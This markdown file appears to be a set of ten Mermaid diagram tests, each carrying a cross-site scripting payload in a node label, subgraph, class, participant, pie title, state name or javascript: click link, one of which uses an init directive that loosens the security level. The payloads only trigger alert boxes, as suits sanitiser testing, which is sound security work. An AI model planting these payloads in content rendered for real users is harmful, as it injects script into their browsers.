# Mermaid Test Diagrams

## Test 1: Class diagram with generic XSS

```mermaid
classDiagram
    class Foo~<img src=x onerror=alert(document.domain)>~
```

## Test 2: Click callback

```mermaid
graph TD
    A["Click me"]
    click A href "javascript:alert(document.domain)"
```

## Test 3: Init directive override

```mermaid
%%{init: {"securityLevel": "loose"}}%%
graph TD
    A["Click me"]
    click A href "javascript:alert(document.domain)"
```

## Test 4: XSS in node label

```mermaid
graph TD
    A["<img src=x onerror=alert(document.domain)>"]
```

## Test 5: Flowchart with HTML entity bypass

```mermaid
graph TD
    A["<details open ontoggle=alert(document.domain)><summary>test</summary></details>"]
```

## Test 6: Sequence diagram with XSS

```mermaid
sequenceDiagram
    participant A as <img src=x onerror=alert(document.domain)>
    A->>B: Hello
```

## Test 7: Class with method XSS

```mermaid
classDiagram
    class Exploit {
        +<img src=x onerror=alert(1)> method()
    }
```

## Test 8: Subgraph label XSS

```mermaid
graph TD
    subgraph "<img src=x onerror=alert(document.domain)>"
        A --> B
    end
```

## Test 9: Pie chart title XSS

```mermaid
pie title <img src=x onerror=alert(document.domain)>
    "A" : 50
    "B" : 50
```

## Test 10: State diagram XSS

```mermaid
stateDiagram-v2
    [*] --> <img src=x onerror=alert(1)>
```

